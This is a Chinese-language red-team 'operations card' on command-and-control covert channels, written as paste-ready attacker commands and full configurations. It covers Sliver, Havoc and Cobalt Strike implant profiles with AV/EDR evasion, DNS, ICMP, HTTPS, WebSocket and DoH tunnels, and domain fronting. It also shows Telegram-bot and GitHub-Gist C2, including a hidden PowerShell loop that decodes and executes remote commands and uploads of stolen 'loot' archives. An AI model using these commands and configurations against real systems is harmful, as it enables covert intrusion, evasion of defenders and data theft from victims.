# C2-COVERT-CHANNELS — C2 隐蔽通道作战卡

> **本卡定位**：通道层。拿到执行权限之后"怎么把指令送进去、把数据带出来"的全部原语：框架部署 → 隧道协议 → 域前置与公共服务滥用 → 代理链 → 隐蔽规避 → LOLBAS 白利用 → 基础设施与选型。
> **本卡定位**：每手法固定四件套——服务端命令 / 客户端命令 / 流量特征 / 带宽量级。命令是可直接粘贴的完整行，参数写成 `[占位符]`，不改写、不抽象。
> **本卡定位**：选型顺序是"先量目标出网条件，再定通道"。出网条件是硬约束（DNS only 场景 443 隧道全废），带宽决定能干什么活（DNS 隧道 5 KB/s 只够 shell + 小文件），存活率决定值不值得铺。
> **判据速查**：全 36 节的「节 / 前置（工具·端口·权限）/ 成功判据 / 失败特征」四列总表在文末 → [判据速查表（全 36 节）](#判据速查表全-36-节)

## 目录

1. 框架部署（Sliver / Havoc / CS profile / 6 框架对比）
2. 隧道协议（DNS / ICMP / HTTP(S) / WebSocket / DoH）
3. 域前置与公共服务滥用（Fronting / Domain Borrowing / TG / Gist / Discord / S3）
4. 代理链（ligolo-ng / proxychains4 / ssh 三种转发 / 多级串联）
5. 隐蔽规避（JA3-JA4 / sleep-jitter / Malleable / 间接 syscall / unhooking / ETW / 注入对比）
6. LOLBAS 白利用（6 条完整命令行）
7. 基础设施 + 选型（域名证书 / VPS / IP 轮换 / 反溯源 / 出网条件决策表）

---

## 一、框架部署

### 1.1 Sliver（server + mtls + profile）

```bash
# 安装（Linux VPS，装到 /root/sliver-server）
curl -fsSL https://sliver.sh/install | sudo bash

# 启动服务端（交互 console）
/root/sliver-server

# console 内：建 mTLS listener，导出配置
mtls --lhost 0.0.0.0 --lport 443 --save /root/c2/mtls.cfg

# console 内：用外部 profile 生成 shellcode 载荷
profiles new --mtls cdn.example.com:443 --os windows --arch amd64 \
  --format shellcode --skip-symbols --evasion slv-win-shell
generate --profile slv-win-shell --save /root/c2/beacon.bin

# console 内：直接生成 beacon（不落 profile），60s 心跳 35% 抖动
generate beacon --mtls cdn.example.com:443 --os windows --arch amd64 \
  --seconds 60 --jitter 35 --name OneDriveSync --save /root/c2/OneDriveSync.exe

# console 内：备选传输
generate --http https://cdn.example.com --os windows --arch amd64 --save /root/c2/h.exe
generate --dns t.example.com --os windows --arch amd64 --save /root/c2/d.exe
generate --wg --os linux --arch amd64 --save /root/c2/wg.elf

# console 内：多操作员
multiplayer --lport 31337
new-operator --name op2 --lport 31337

# console 内：核对
jobs
implants
sessions
```

**profile 文件全文（`profiles/slv-win-shell.yaml`）**

```yaml
# Sliver profile = ImplantConfig 的 YAML 序列化
mtls_c2:
  - host: "cdn.example.com"
    port: 443
obfuscate_symbols: true
garble: true
evasion: true
canaries: ["/etc/passwd", "C:\\Windows\\System32\\drivers\\etc\\hosts"]
poll_timeout: 300
max_connection_errors: 10
reconnect_interval: 60
beacon_interval: 60
beacon_jitter: 35
limit_datetime: "2026-06-01T00:00:00Z"
limit_domain: "corp.example.local"
```

**客户端（Windows 靶机侧，落地后手动起）**

```powershell
# 直接执行生成的 exe
C:\Users\<USER>\OneDriveSync.exe

# 或 shellcode 注入器加载 beacon.bin（Sleep mask 后跑）
$b=[IO.File]::ReadAllBytes("C:\Users\<USER>\b.bin")
# 用 [占位符] 注入器（Donut / sRDI / 自研）加载
```

- **流量特征**：mTLS = 完整 TLS 1.3 握手 + 客户端证书；SNI 为 `cdn.example.com`；上行 HTTP/2 POST 固定长度（默认 4 KB 分片），下行长连接；JA3 为 Go crypto/tls 默认指纹（未加 uTLS 时）
- **带宽量级**：交互会话 30–200 KB/s；文件上传受 listener 并发限制，单 session 3–15 MB/s（局域网段）/ 1–5 MB/s（公网 443）
- **存活率**：mTLS 在只放 443 的环境里最高；`--skip-symbols` 让体积降到 8–12 MB，利于小块落地

**判据**：`generate` 回 `Saved executable to /root/c2/OneDriveSync.exe` 且 `ls -l` 体积 8–12 MB；被控侧跑起来后 `sliver > sessions` 出现该 session，`ping` 回 RTT。

### 1.2 Havoc（teamserver + yaotl profile）

```bash
# 服务端
git clone https://github.com/HavocFramework/Havoc.git && cd Havoc
make
sudo ./havoc server --profile ./profiles/havoc.yaotl -v

# 操作端（Windows/Linux GUI 客户端）
./havoc client
# client 内登录：[Host]=[VPS_IP] [Port]=40056 [User]=[OP] [Password]=[TEAM_PASS]
# Demon 会话内
sleep 10
jitter 30
```

**profile 关键项（`profiles/havoc.yaotl`）**

```hjson
Teamserver {
    Host = "0.0.0.0"
    Port = 40056
    Password = "[TEAM_PASS]"
}

Operators {
    user = "[OP]"
    password = "[OP_PASS]"
}

Demon {
    Sleep = 10
    Jitter = 30
    TrustedParentProcess = "C:\\Windows\\System32\\RuntimeBroker.exe"
    IndirectSyscall = true
    StackSpoof = "ReturnAddress"
    AMSI = true
    ETW = true
}

Listener {
    Name = "https-front"
    Hosts = ["cdn.example.com"]
    HostBind = "0.0.0.0"
    PortBind = 443
    PortConn = 443
    Protocol = "Https"
    UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
    Uris = ["/api/v1/ping", "/assets/app.js", "/static/font.woff2"]
    Headers = ["Content-Type: application/json", "X-Requested-With: XMLHttpRequest"]
    Injection = {
        Spawn64 = "C:\\Windows\\System32\\dllhost.exe"
        Spawn32 = "C:\\Windows\\SysWOW64\\dllhost.exe"
    }
}

Service {
    Endpoint = "https://cdn.example.com/api/v1/ping"
    Password = "[SVC_PASS]"
}
```

- **流量特征**：默认 HTTPS（wininet/WinHTTP 系），URI 轮换三选一，UA 与 Chrome 一致但 TLS 指纹是 Schannel（Win10 上 JA3 与真 Chrome 不同，是主要破口）；`IndirectSyscall=true` 时行为侧无 `ntdll` 直接调用栈
- **带宽量级**：10–150 KB/s 交互；文件分块 512 KB 默认，上行 1–8 MB/s
- **存活率**：HTTPS listener 在 443 only 环境稳；DNS listener 需自建权威 NS

**判据**：`./havoc server -v` 打印 `Listening on 0.0.0.0:40056`，client 登录进主界面，Demon 卡片出现且 `shell whoami` 回显 `[DOMAIN]\[USER]`。

### 1.3 Cobalt Strike profile（sleep / jitter / stage.transform-obfuscate / post-ex.spawnto）

```bash
# 服务端（kill date 作为第 4 参数）
./teamserver 10.10.10.5 [TEAM_PASS] ./profiles/c2.profile 2026-06-01

# 客户端
./cobaltstrike
# Beacon 内
sleep 60 37
spawnto x64 %windir%\sysnative\dllhost.exe
```

**profile 全文（`profiles/c2.profile`）**

```text
# 全局节流
set sleeptime "60000";
set jitter    "37";
set data_jitter "128";
set useragent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36";
set host_stage "false";
set tcp_frame_header "\x80\x00\x00\x00";
set tasks_max_size "1048576";

http-config {
    set headers "Date, Server, Content-Length, Keep-Alive, Connection, Content-Type";
    header "Server" "nginx";
    header "X-Powered-By" "PHP/8.1.27";
    set trust_x_forwarded_for "true";
    set block_useragents "curl*,python*,wget*,go-http-client*";
}

http-get {
    set uri "/api/v2/config /assets/js/main.js /static/img/logo.png";
    client {
        header "Accept" "application/json, text/plain, */*";
        header "Referer" "https://cdn.example.com/";
        metadata {
            base64url;
            prepend "sid=";
            header "Cookie";
        }
    }
    server {
        output {
            base64;
            prepend "{\"code\":0,\"data\":\"";
            append "\"}";
            print;
        }
    }
}

http-post {
    set uri "/api/v2/telemetry";
    client {
        header "Content-Type" "application/json";
        id {
            base64url;
            prepend "uid=";
            header "X-Client-Id";
        }
        output {
            base64;
            print;
        }
    }
    server {
        output {
            base64;
            print;
        }
    }
}

http-stager {
    set uri_x86 "/jquery-3.3.1.min.js";
    set uri_x64 "/bootstrap.bundle.min.js";
    client {
        header "Accept" "*/*";
        parameter "v" "2.1.4";
    }
    server {
        output {
            print;
        }
    }
}

stage {
    set checksum       "0";
    set compile_time   "20 Nov 2023 08:12:34";
    set entry_point    "1048576";
    set image_size_x86 "6291456";
    set image_size_x64 "6291456";
    set name           "wwlib.dll";
    set rich_header    "\x00\x00\x00\x00";
    set obfuscate      "true";
    set cleanup        "true";
    set transform-obfuscate "true";
    set sleep_mask     "true";
    set smart_inject   "true";
}

process-inject {
    set allocator "NtMapViewOfSection";
    set min_alloc "16384";
    set startrwx "false";
    set userwx   "false";
    transform-x86 { prepend "\x90\x90\x90\x90"; }
    transform-x64 { prepend "\x90\x90\x90\x90"; }
    execute {
        CreateThread "ntdll.dll!RtlUserThreadStart+0x24";
        CreateRemoteThread "kernel32.dll!LoadLibraryA";
        SetThreadContext;
        RtlCreateUserThread;
    }
}

post-ex {
    set spawnto_x86 "%windir%\\syswow64\\dllhost.exe";
    set spawnto_x64 "%windir%\\sysnative\\dllhost.exe";
    set obfuscate "true";
    set smart_inject "true";
    set thread_hint "ntdll.dll!RtlUserThreadStart+0x24";
    set pipename "msagent_[0-9a-f]{4}, status_([0-9a-f]{6})";
    set keylogger "GetAsyncKeyState";
}
```

- **流量特征**：sleep 期间零流量（`data_jitter` 让上下行长度也抖动）；URI 三选一轮换；Cookie/X-Client-Id 承载元数据；`host_stage=false` 后无二次下载（省一次可疑 GET，代价是载荷体积）
- **带宽量级**：sleep 60s 时均值 2–8 KB/s；活跃交互 50–300 KB/s；`transform-obfuscate` 让 stager 体积 +30%
- **存活率**：`stage.obfuscate + transform-obfuscate + process-inject.allocator=NtMapViewOfSection` 三件套齐开时，内存扫描命中率明显下降；`host_stage=false` 是被抓包时最干净的选择

**判据**：`./c2lint ./profiles/c2.profile` 退出码 0 且无 `ERROR`，`ss -lntp` 见 `:443` 与 `:50050`，Beacon 上线后 `sleep 60 37` 的回连间隔落在 37.8–82.2 s。

### 1.4 六框架对比

| 框架 | License | 默认协议 | 隐蔽性（开箱） | 上手难度 | 备注 |
|---|---|---|---|---|---|
| Sliver | GPLv3 | mTLS / WG / HTTP / DNS | 高（`--evasion`+garble 后体积/符号干净） | 中 | 单二进制、多操作员、arm64 原生 |
| Havoc | MIT | HTTPS / SMB | 高（IndirectSyscall+StackSpoof 内置） | 中高 | Demon 全功能，profile 为 yaotl(hjson) |
| Cobalt Strike | 商业（$5,900/操作员/年） | HTTPS / SMB / TCP | 中高（靠 Malleable 手调） | 低 | 生态最成熟，注入链最全 |
| Mythic | BSD-3 | HTTPS / HTTP / WS | 中高（Agent 决定） | 中 | Web UI、容器化、Agent 可自写 |
| Brute Ratel | 商业（授权制） | HTTPS / DoH / SMB | 极高（默认 sleepmask+调用栈伪造） | 中 | 默认即对抗 EDR，价格与门槛高 |
| Metasploit | BSD-3 | TCP / HTTPS | 低（meterpreter 特征公开） | 低 | 打点验证快，长驻不合适 |

---

## 二、隧道协议

**判据**：选定的框架 30 min 内 server 起得来、首条会话落地（`sessions` / tabs / Agents 列表非空）；起不来就按表换下一个，不进下一步。

### 2.1 DNS 隧道（iodine）

```bash
# ---- 服务端（VPS，需把 t1.example.com 的 NS 指到本机）----
apt install -y iodine
# -f 前台 -c 关客户端 IP 检查 -P 密码 -n 公网IP 隧道路由 10.0.0.0/24
iodined -f -c -P '[DNS_PASS]' -n [VPS_PUB_IP] 10.0.0.1 10.0.0.0/24 t1.example.com
# 排障：-DD 双调试
iodined -f -DD -P '[DNS_PASS]' 10.0.0.1 10.0.0.0/24 t1.example.com

# ---- 客户端（被控侧，Linux）----
iodine -f -P '[DNS_PASS]' -m 1400 -T TXT -O NULL -M 512 t1.example.com
ip addr add 10.0.0.2/24 dev dns0 2>/dev/null; ip link set dns0 up
ip route add 10.10.10.0/24 via 10.0.0.1 dev dns0
# 客户端出 SOCKS（被控侧还有 ssh 时最省事）
ssh -N -D 0.0.0.0:1080 root@10.0.0.1

# ---- 客户端（Windows，需自带编译版 iodine.exe）----
iodine.exe -f -P "[DNS_PASS]" -m 1400 -T TXT -O NULL t1.example.com
```

**TXT / NULL 选择**

| 记录类型 | 上行载荷 | 下发能力 | 穿透性 | 用法 |
|---|---|---|---|---|
| TXT | 单包 200–255 B（base64 膨胀 33%） | 需权威 NS 支持大 TXT，多解析器截断 | 中（部分递归解析器重写 TXT） | 默认首选，`-T TXT -O NULL` |
| NULL | 二进制直传，单包 512 B 起 | 同上，防火墙对 NULL 更敏感 | 低（部分出口直接丢 NULL） | `-T NULL -O TXT`，TXT 被剥时互换 |
| CNAME/A | 极小 | 差 | 高（几乎全放） | 只做心跳保活，不跑数据 |

- **服务端命令**：`iodined -f -c -P '[DNS_PASS]' -n [VPS_PUB_IP] 10.0.0.1 10.0.0.0/24 t1.example.com`
- **客户端命令**：`iodine -f -P '[DNS_PASS]' -m 1400 -T TXT -O NULL t1.example.com`
- **流量特征**：单客户端每秒 20–80 个 DNS 查询，QNAME 前 30–50 字符高熵 base64，QTYPE 集中 TXT/NULL，TTL 固定 0，目标 NS 固定（递归解析器日志里是一条超长域名链）
- **带宽量级**：3–5 KB/s（约 30–40 kbps），MTU 默认 1024、`-m 1400` 提升 20–30%；往返 120–350 ms，RDP 类交互无望，SSH/HTTP 代理可用

**判据**：`ip a` 出现 `dns0`（`10.0.0.2/24`）且 `ping <tunnel_ip>`（`10.0.0.1`）通，iodined 侧日志打 `Connection established`。

### 2.2 ICMP 隧道（ptunnel / icmpsh）

```bash
# ---- ptunnel 服务端（VPS，root）----
ptunnel -x '[ICMP_PASS]'
# 显式指定转发：把本地 22 通过 ICMP 暴露
ptunnel -x '[ICMP_PASS]' -l 10.0.0.1 -lp 2222 -da 127.0.0.1 -dp 22

# ---- ptunnel 客户端（被控侧）----
# 把 VPS 的 8000 本地化，再由 VPS 侧代理到内网 22
ptunnel -p [VPS_IP] -lp 8000 -da 127.0.0.1 -dp 22 -x '[ICMP_PASS]'
ssh -p 8000 root@127.0.0.1

# ---- icmpsh（反弹 shell，Linux 控 Windows）----
# 控端：先关本机 ICMP 回显应答，避免内核抢包
sysctl -w net.ipv4.icmp_echo_ignore_all=1
./icmpsh_m.py [ATTACKER_IP] [TARGET_IP]

# 被控端（Windows，管理员）
icmpsh.exe -t [ATTACKER_IP] -d 500 -b 30 -s 128
```

- **服务端命令**：`ptunnel -x '[ICMP_PASS]'`；`sysctl -w net.ipv4.icmp_echo_ignore_all=1 && ./icmpsh_m.py [ATTACKER_IP] [TARGET_IP]`
- **客户端命令**：`ptunnel -p [VPS_IP] -lp 8000 -da 127.0.0.1 -dp 22 -x '[ICMP_PASS]'`；`icmpsh.exe -t [ATTACKER_IP] -d 500 -b 30 -s 128`
- **流量特征**：连续 ICMP Echo Request/Reply，payload > 64 B 且内容非递增序列；`icmpsh` 的 request 与 reply 数量 1:1 且间隔恒为 `-d` 毫秒；网关/防火墙对 ICMP 载荷长度与频率的基线偏离
- **带宽量级**：ptunnel 20–60 KB/s（丢包 5% 时降到 5 KB/s 以下）；icmpsh 只有 200–800 B/s，够交互 shell，跑不动文件

**判据**：客户端 `ptunnel` 打 `tunnel established`，`ssh -p 8000 root@127.0.0.1` 拿到 `SSH-2.0-OpenSSH` banner；icmpsh 控端出 `cmd>`。

### 2.3 HTTP/HTTPS 隧道（chisel + frp）

```bash
# ---- chisel 服务端（VPS，反向 SOCKS5 + 证书指纹固定）----
chisel server -v -p 8080 --socks5 --reverse \
  --key [CHISEL_FP] --keyfile /root/c2/chisel.key
# TLS 版（自签，客户端 --fingerprint 固定）
chisel server -v -p 443 --tls-cert /root/c2/fullchain.pem \
  --tls-key /root/c2/privkey.pem --socks5 --reverse

# ---- chisel 客户端（被控侧）----
# 反弹 SOCKS5（服务端监听 127.0.0.1:1080）
chisel client --fingerprint [CHISEL_FP] https://[VPS_IP]:443 R:socks
# 本地端口转内网 RDP
chisel client --fingerprint [CHISEL_FP] https://[VPS_IP]:443 3389:10.10.10.20:3389
# 服务端开端口转发到被控侧本地服务
chisel client --fingerprint [CHISEL_FP] https://[VPS_IP]:443 R:8081:127.0.0.1:80
```

**frps.ini（VPS，全文）**

```ini
[common]
bind_addr = 0.0.0.0
bind_port = 7000
kcp_bind_port = 7000
vhost_http_port = 8080
vhost_https_port = 8443
subdomain_host = frp.example.com
tls_only = true
tls_cert_file = /root/c2/fullchain.pem
tls_key_file = /root/c2/privkey.pem
authentication_method = token
token = [FRP_TOKEN]
max_pool_count = 50
max_ports_per_client = 0
allow_ports = 2000-3000,3001,3002,30000-40000
heartbeat_timeout = 90
log_file = /var/log/frps.log
log_level = info
log_max_days = 3
dashboard_port = 7500
dashboard_user = admin
dashboard_pwd = [DASH_PASS]
```

**frpc.ini（被控侧，全文）**

```ini
[common]
server_addr = [VPS_IP]
server_port = 7000
token = [FRP_TOKEN]
tls_enable = true
protocol = tcp
pool_count = 5
login_fail_exit = false
heartbeat_interval = 30
heartbeat_timeout = 90
log_file = C:\Windows\Temp\frpc.log
log_level = info

[socks5]
type = tcp
remote_port = 1080
plugin = socks5
plugin_user = [SOCKS_USER]
plugin_passwd = [SOCKS_PASS]
use_encryption = true
use_compression = true

[rdp]
type = tcp
local_ip = 127.0.0.1
local_port = 3389
remote_port = 13389
use_encryption = true

[http-beacon]
type = http
custom_domains = frp.example.com
local_port = 8082
use_encryption = true
```

**frp ≥0.52 的 TOML 等价体（`frpc.toml`）**

```toml
serverAddr = "[VPS_IP]"
serverPort = 7000
auth.method = "token"
auth.token = "[FRP_TOKEN]"
transport.tls.enable = true
transport.poolCount = 5

[[proxies]]
name = "socks5"
type = "tcp"
remotePort = 1080
transport.useEncryption = true
transport.useCompression = true
[proxies.plugin]
type = "socks5"
plugin_user = "[SOCKS_USER]"
plugin_passwd = "[SOCKS_PASS]"
```

- **服务端命令**：`chisel server -v -p 443 --tls-cert ... --socks5 --reverse`；`./frps -c frps.ini`
- **客户端命令**：`chisel client --fingerprint [FP] https://[VPS_IP]:443 R:socks`；`frpc.exe -c frpc.ini`
- **流量特征**：chisel 是长连 TLS + 自定义握手（首包含 `chisel` 版本标识，可被主动指纹）；frp 心跳每 30 s 一次的小包（约 60 B）最显眼，`tls_enable=true` 后握手为 Go tls；vhost 模式下 Host 头为 `frp.example.com`
- **带宽量级**：chisel 单一 SOCKS 5–40 MB/s（本地回环）/ 2–20 MB/s（公网）；frp + 加密 1–10 MB/s，RDP 流畅需 ≥2 MB/s

**判据**：chisel server 日志 `server: Listening on ...`，client 打 `Connected` 且 `curl --socks5 127.0.0.1:1080 http://ifconfig.me` 回出口 IP；frpc 日志 `start proxy success` 且 `ss -lntp` 见 1080 / 13389。

### 2.4 WebSocket 隧道（wstunnel）

```bash
# ---- 服务端（v10 语法）----
wstunnel server --restrict-to 127.0.0.1:8080 --restrict-http-upgrade-path-prefix /ws wss://[::]:443
# 自签证书场景
wstunnel server --tls-certificate /root/c2/fullchain.pem --tls-key /root/c2/privkey.pem wss://[::]:443

# ---- 客户端（被控侧）----
# 本地 SOCKS5，走 WSS
wstunnel client -L socks5://127.0.0.1:1080 --connection-min-idle 5 wss://cdn.example.com
# 单端口转发
wstunnel client -L tcp://127.0.0.1:3389:10.10.10.20:3389 wss://cdn.example.com:443
# 反向：把被控侧本地 22 顶到服务端 2222
wstunnel client -R tcp://0.0.0.0:2222:127.0.0.1:22 wss://cdn.example.com

# 旧版（v7/v8）等价写法
wstunnel -s 443 ; wstunnel -c -L socks5://127.0.0.1:1080 wss://cdn.example.com
```

- **服务端命令**：`wstunnel server --restrict-to 127.0.0.1:8080 wss://[::]:443`
- **客户端命令**：`wstunnel client -L socks5://127.0.0.1:1080 wss://cdn.example.com`
- **流量特征**：标准 HTTP/1.1 Upgrade（`Upgrade: websocket`、`Sec-WebSocket-Key`），之后全是 `Binary Frame` 且长度恒定分片；Nginx 前置时 `proxy_set_header Upgrade $http_upgrade` 必须开；长连不主动断，靠 ping/pong 保活
- **带宽量级**：8–60 MB/s（同机房）/ 3–30 MB/s（公网）；WS 帧开销 2–14 B，适合大文件外带

**判据**：client 打 `Tunnel established`，`curl -x socks5h://127.0.0.1:1080 http://ifconfig.me` 回 IP，服务端日志出现新连接。

### 2.5 DoH 隧道（dnscrypt-proxy 承载）

```bash
# 安装与自检
apt install -y dnscrypt-proxy
dnscrypt-proxy -config /etc/dnscrypt-proxy/dnscrypt-proxy.toml -check
systemctl restart dnscrypt-proxy

# 被控侧把 iodine 的解析指向本机 dnscrypt-proxy（53），
# 上游走 443 DoH，DNS 隧道流量对外呈现为 HTTPS
iodine -f -P '[DNS_PASS]' -T TXT -O NULL -m 1400 t1.example.com
# /etc/resolv.conf 与 iodine 的 -r 参数都指 127.0.0.1
```

**`dnscrypt-proxy.toml`（关键项全文）**

```toml
listen_addresses = ['127.0.0.1:53']
max_clients = 250
ipv4_servers = true
ipv6_servers = false
dnscrypt_servers = true
doh_servers = true
odoh_servers = false
require_dnssec = false
require_nolog = true
require_nofilter = true
force_tcp = false
timeout = 5000
keepalive = 30
cert_refresh_delay = 240
bootstrap_resolvers = ['9.9.9.11:53', '1.1.1.1:53']
ignore_system_dns = true
netprobe_timeout = 60
netprobe_address = '9.9.9.9:53'
block_ipv6 = true
cache = true
cache_size = 4096
cache_min_ttl = 2400
cache_max_ttl = 86400
cache_neg_min_ttl = 60
cache_neg_max_ttl = 600

[static]
  [static.'c2-doh']
  stamp = 'sdns://[STAMP_FOR_YOUR_DOH_RESOLVER]'

[sources]
  [sources.'public-resolvers']
  urls = ['https://raw.githubusercontent.com/DNSCrypt/dnscrypt-resolvers/master/v3/public-resolvers.md']
  cache_file = '/var/cache/dnscrypt-proxy/public-resolvers.md'
  minisign_key = 'RWQf6LRCGA9i53mlYecO4IzT51TGPpvWucNSCh1CBM0QTaLn73Y7GFO3'
  refresh_delay = 72
  prefix = ''
```

- **服务端命令**：DoH 端点用自有域名 + 正规 DV 证书（`https://doh.example.com/dns-query`），前置 Nginx 反代到 `127.0.0.1:8053`；`dnscrypt-proxy` 只做被控侧出口伪装
- **客户端命令**：`dnscrypt-proxy -config dnscrypt-proxy.toml` + `iodine ... t1.example.com`
- **流量特征**：对目标出口是纯 443 HTTPS（`application/dns-message` POST，base64url `?dns=` GET）；对权威 NS 仍是 DNS 查询 —— 检测点落在"内网主机向外部 DoH 端点建连"而非 DNS 协议本身
- **带宽量级**：DoH 引入 2 个 RTT 额外开销，DNS 隧道实得 3–4 KB/s；单次 DoH POST 上限 64 KB，适合小文件分块

---

## 三、域前置与公共服务滥用

**判据**：`dnscrypt-proxy -check` 打 `Configuration successfully checked`、`systemctl is-active dnscrypt-proxy` 为 `active`，对 `https://doh.example.com/dns-query` 的 POST 回出 DNS 应答报文。

### 3.1 域前置（原理 / CDN 选择 / 当前可用性）

原理：TLS SNI 写正常域名 A（CDN 边缘按 SNI 选证书并解密），HTTP `Host` 写攻击者域名 B。CDN 边缘若按 `Host` 回源，则流量在中间设备看来是"访问 A"，实际到 B。

```bash
# 探测某 CDN 边缘是否按 Host 回源（响应体/状态码差异）
curl -sv --resolve cdn.example.com:443:[CDN_EDGE_IP] https://cdn.example.com/ \
  -H "Host: [ORIGIN_HOST]" 2>&1 | grep -Ei '< HTTP|< location|subject:|issuer:'

# 证书覆盖范围（能否用同一张证书承载 SNI）
openssl s_client -connect [CDN_EDGE_IP]:443 -servername [FRONT_DOMAIN] \
  -alpn h2 </dev/null 2>/dev/null | openssl x509 -noout -subject -issuer -ext subjectAltName

# Host 与 SNI 不一致时的行为差异（回源 vs 400）
for h in [FRONT_DOMAIN] [ORIGIN_HOST]; do
  echo "== $h"; curl -s -o /dev/null -w '%{http_code} %{size_download}\n' \
    --resolve [FRONT_DOMAIN]:443:[CDN_EDGE_IP] https://[FRONT_DOMAIN]/ -H "Host: $h"
done

# 用 CDN 自带的回源日志/头确认（CloudFront 会带 X-Cache、Via）
curl -sI https://[FRONT_DOMAIN]/ -H "Host: [ORIGIN_HOST]" | grep -Ei 'x-cache|via|x-served-by'
```

| CDN | 域前置可用性 | 判定依据 |
|---|---|---|
| CloudFront | 已关闭（2018 后） | 边缘按 SNI 校验 `Host` 归属，Host 与 SNI 不匹配直接 403 |
| Google Front End | 已关闭 | SNI 与 Host 强绑定 |
| Azure FD / Akamai | 部分端点 | 共享证书 + 按 Host 回源的自建配置仍可用 |
| Cloudflare | 不成立 | 按 SNI 定 zone，Host 不参与回源选择 |
| Fastly | 不成立 | VCL 层校验 Host |
| 自建 CDN 边缘 | 成立 | 自己写 `proxy_set_header Host` 就还原了整套机制 |

**当前结论**：大厂通用域前置已基本关闭，实战改走两条替代：① **Domain Borrowing** —— 借用大品牌域名（其 CNAME 链指向 CDN），使 SNI 落在 `*.brand.com` 证书覆盖内；② 自建边缘（多 VPS + Nginx/HAProxy）自己实现 SNI-Host 分离。

```bash
# Domain Borrowing 侦察：找 CNAME 指向 CDN 且证书覆盖泛域名的目标
for d in $(cat subs.txt); do
  c=$(dig +short CNAME "$d")
  case "$c" in *cloudfront.net*|*azureedge.net*|*akamai*|*fastly*) echo "$d -> $c";; esac
done

# 借用后验证：SNI 用品牌域名，Host 用自有回源
curl -sv --resolve api.brand.example:443:[CDN_EDGE_IP] https://api.brand.example/health \
  -H "Host: [YOUR_ORIGIN]" 2>&1 | tail -20
```

- **服务端命令**：自建边缘 `nginx -c /etc/nginx/front.conf`（`server_name api.brand.example; proxy_pass https://[TEAM_SERVER]; proxy_set_header Host [TEAM_SERVER];`）
- **客户端命令**：implant 内写死 SNI `api.brand.example` + `Host` 头 `[YOUR_ORIGIN]`（Sliver `--domain`/CS profile `header "Host"`）
- **流量特征**：TLS 握手 SNI 与明文 Host 不一致（能做 SNI-Host 一致性校验的中间设备都会命中）；证书为第三方品牌
- **带宽量级**：等同前置 CDN 的回源带宽，1–50 MB/s

**判据**：`curl --resolve` 到 CDN 回源站内容（200 加自有 body）、证书 SAN 为前置域名，即 SNI 与 Host 不同；两个 Host 的响应体不同才算按 Host 回源。

### 3.2 Telegram Bot API 轮询（sendMessage 任务队列）

```bash
# 建 bot 后先取 chat_id
curl -s "https://api.telegram.org/bot[TG_TOKEN]/getMe"
curl -s "https://api.telegram.org/bot[TG_TOKEN]/getUpdates?offset=0&limit=1"

# 控端下发任务（sendMessage）
curl -s -X POST "https://api.telegram.org/bot[TG_TOKEN]/sendMessage" \
  -d "chat_id=[CHAT_ID]" -d "disable_notification=true" \
  --data-urlencode "text=[CMD_ID]|$(echo -n 'whoami /priv' | base64 -w0)"

# 被控侧长轮询取任务（timeout=50，offset 递增）
curl -s "https://api.telegram.org/bot[TG_TOKEN]/getUpdates?offset=[OFFSET]&timeout=50&allowed_updates=%5B%22message%22%5D"

# 回传文本
curl -s -X POST "https://api.telegram.org/bot[TG_TOKEN]/sendMessage" \
  -d "chat_id=[CHAT_ID]" --data-urlencode "text=[CMD_ID]|$(base64 -w0 out.txt)"

# 回传文件（≤50 MB，Bot API 上限）
curl -s -F "chat_id=[CHAT_ID]" -F "document=@/tmp/loot.7z" \
  "https://api.telegram.org/bot[TG_TOKEN]/sendDocument"

# 取文件
curl -s "https://api.telegram.org/bot[TG_TOKEN]/getFile?file_id=[FILE_ID]"
curl -s -o loot.7z "https://api.telegram.org/file/bot[TG_TOKEN]/[FILE_PATH]"

# 被控侧 PowerShell 单行轮询（无 curl 环境）
powershell -nop -w hidden -c "$t='[TG_TOKEN]';$c='[CHAT_ID]';$o=0;while(1){$r=irm \"https://api.telegram.org/bot$t/getUpdates?offset=$o&timeout=50\";foreach($u in $r.result){$o=$u.update_id+1;$x=$u.message.text;if($x){iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($x.Split('|')[1])))}}}"
```

- **服务端命令**：`sendMessage` 下发 + `getFile` 取回
- **客户端命令**：`getUpdates?offset=..&timeout=50` 长轮询 + `sendDocument` 回传
- **流量特征**：目标出网只剩 `api.telegram.org:443`（TLS 指纹为官方 SDK/Go/PowerShell）；`getUpdates` 每 50 s 一次、无任务时返回 `{"ok":true,"result":[]}`；消息文本高熵 base64
- **带宽量级**：文本 1–3 KB/s 有效；文件 200 KB/s–2 MB/s（受 TG 侧限速）；单文件 50 MB 上限

**判据**：`getMe` 回 `"ok":true`，`getUpdates` 的 `.result[].message.text` 非空（带 `[CMD_ID]` 前缀），`sendDocument` 回 `file_id`。

### 3.3 GitHub Gist 轮询

```bash
# 控端建私有 gist（PAT 需 gist scope）
curl -s -X POST -H "Authorization: token [GH_PAT]" \
  -H "Accept: application/vnd.github+json" \
  https://api.github.com/gists \
  -d '{"description":"cfg","public":false,"files":{"task.txt":{"content":"[CMD_ID]|aGVsbG8="}}}'

# 被控侧读（Accept: raw 直接拿正文）
curl -s -H "Authorization: token [GH_PAT]" \
  -H "Accept: application/vnd.github.raw" \
  https://api.github.com/gists/[GIST_ID]

# 被控侧写回（PATCH 覆盖 task.txt）
curl -s -X PATCH -H "Authorization: token [GH_PAT]" \
  https://api.github.com/gists/[GIST_ID] \
  -d '{"files":{"task.txt":{"content":"[CMD_ID]|cmVzdWx0"}}}'

# 低特征替代：走 gist 的 git 远端（无 API 计数）
git clone https://[GH_PAT]@gist.github.com/[GIST_ID].git g && cd g \
  && echo "[CMD_ID]|cmVzdWx0" > task.txt && git commit -am x -q && git push -q

# 版本历史取回（每次 PATCH 一个 revision，天然留审计）
curl -s -H "Authorization: token [GH_PAT]" \
  "https://api.github.com/gists/[GIST_ID]/commits?per_page=100"
```

- **服务端命令**：`POST /gists` 建、`PATCH /gists/{id}` 改
- **客户端命令**：`GET /gists/{id}`（raw）+ `PATCH` 回写
- **流量特征**：`api.github.com:443`，UA 为 curl/git；轮询周期固定时表现为定时 GET（无 ETag 缓存命中则每次都传全文）；PAT 在 Authorization 头明文（被代理日志记录时是硬证据）
- **带宽量级**：单文件 1 MB 上限（API 文本），整 gist 约 10 MB；轮询 0.5–2 KB/s；git 方式单次 push 更快但留下完整提交历史

